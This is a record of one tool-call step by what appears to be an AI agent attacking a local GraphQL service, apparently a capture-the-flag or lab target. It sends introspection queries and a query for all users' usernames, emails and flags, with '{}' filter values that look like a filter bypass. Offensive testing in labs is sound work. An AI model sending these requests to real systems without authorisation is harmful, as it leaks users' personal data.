# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"graphql_post_introspection","params":{"body":"{\"query\": \"{ __schema { queryType { name } types { name fields { name } } } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"对 /graphql 端点发起 introspection","tool_name":"do_http_request"},{"identifier":"graphql_post_users","params":{"body":"{\"query\": \"{ users(search: \\\"{}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"在 /graphql 端点查询全量用户与 flag","tool_name":"do_http_request"},{"identifier":"graphql_get_query","params":{"method":"GET","query":{"query":"{__schema{types{name}}}"},"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"尝试 GET 方式 introspection","tool_name":"do_http_request"}],"identifier":"graphql_endpoint_probe"}
```

